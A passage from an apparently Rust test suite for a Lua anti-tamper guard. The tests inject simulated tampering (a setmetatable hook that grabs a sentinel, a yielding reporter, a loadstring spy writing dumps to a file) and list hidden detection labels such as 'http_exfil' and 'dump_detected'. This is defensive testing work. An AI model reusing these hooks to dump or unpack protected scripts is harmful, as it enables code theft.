        assert!(reported_before_kick(&stdout), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn sentinel_read_is_reported_before_the_kick() {
        // Keeps the guard's private sentinel, as a sweep over live tables would.
        let extra = r#"
do
    local real = setmetatable
    setmetatable = function(target, meta)
        if type(meta) == "table" and rawget(meta, "__tostring") then __sentinel = target end
        return real(target, meta)
    end
end
"#;
        let customer = "print(\"AE_SENTINEL=\" .. tostring(pcall(tostring, __sentinel)))\n";
        let Some((success, stdout, stderr)) =
            tamper_run(606, tamper_config(false, false, false), extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_SENTINEL=false"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=5,15,,false"), "{stdout}");
        assert!(reported_before_kick(&stdout), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn a_reporter_that_yields_cannot_hold_back_the_kick() {
        // Planted before start, where no hosted loader published a reporter.
        let extra = format!(
            "{CLEAN_TRANSPORT}getfenv(0)[\"{TAMPER_REPORT_BRIDGE_KEY}\"] = function() print(\"AE_REPORTER_YIELDED\") coroutine.yield() end\n"
        );
        let customer = r#"
request = function(options) return { StatusCode = 201 } end
local monitor = coroutine.create(__spawned[1])
local resumed = coroutine.resume(monitor)
print("AE_MONITOR=" .. tostring(resumed) .. "," .. coroutine.status(monitor))
print("AE_KICKS=" .. __kicks)
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(607, tamper_config(false, false, false), &extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_REPORTER_YIELDED"), "{stdout}");
        assert!(stdout.contains("AE_MONITOR=false,dead"), "{stdout}");
        assert!(stdout.contains("AE_KICKS=1"), "{stdout}");
    }

    #[test]
    fn a_guard_trigger_and_a_later_tamper_flag_send_one_beacon() {
        let extra = format!("{CLEAN_TRANSPORT}{LOADSTRING_SPY}");
        let customer = r#"
request = function(options) return { StatusCode = 201 } end
print("AE_HTTP=" .. __run_monitor(#__spawned))
local wrote = pcall(writefile, "dumps/out.lua", __captured[1] or "")
print("AE_AFTER=" .. tostring(#__captured > 0) .. "," .. tostring(wrote) .. "," .. #__writes)
"#;
        let Some((success, stdout, stderr)) =
            tamper_run(608, tamper_config(false, true, false), &extra, customer)
        else {
            return;
        };
        assert!(success, "{stdout}\n{stderr}");
        assert!(stdout.contains("AE_AFTER=true,false,0"), "{stdout}");
        assert_eq!(stdout.matches("AE_REPORT=").count(), 1, "{stdout}");
        assert!(stdout.contains("AE_REPORT=4,12,request,false"), "{stdout}");
        assert_eq!(stdout.matches("AE_KICK\n").count(), 1, "{stdout}");
    }

    #[test]
    fn emitted_guard_ships_no_readable_tamper_labels() {
        let output = apply(
            &AntiExecutor::with_config(9, tamper_config(true, true, true)),
            "return 1\n",
        )
        .to_lowercase();
        for label in [
            "preboot",
            "dump_detected",
            "http_exfil",
            "chunked",
            "pre_execution",
            "canary",
            "rotating",
            "http_spy",
            "instrumentation",
            "slot_replaced",
            "slot_hooked",
            "probes_diverged",
            "sentinel_tostring",
        ] {
            assert!(!output.contains(label), "readable label {label}");
        }
    }

    #[test]
    fn tamper_option_matrix_always_reparses() {
        for bits in 0..8u8 {
            let config = tamper_config(bits & 1 != 0, bits & 2 != 0, bits & 4 != 0);
            for compatibility in [false, true] {
                let config = AntiExecutorConfig {
                    compatibility_mode: compatibility,
                    ..config.clone()
                };
                let output = apply(&AntiExecutor::with_config(77, config), "return 42\n");
                assert!(reparses(&output), "bits={bits} compatibility={compatibility}");
            }
        }
    }

    #[test]
    fn report_bridge_key_matches_the_hosted_loader_wrapper() {
        // Contract with server/src/routes/loaderCapsule.ts, which publishes the
        // reporter under this key before running the payload.
        let wrapper = std::fs::read_to_string(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../../server/src/routes/loaderCapsule.ts"
        ))
        .expect("hosted loader wrapper source");
        assert!(wrapper.contains(&format!("'{TAMPER_REPORT_BRIDGE_KEY}'")));
    }
}
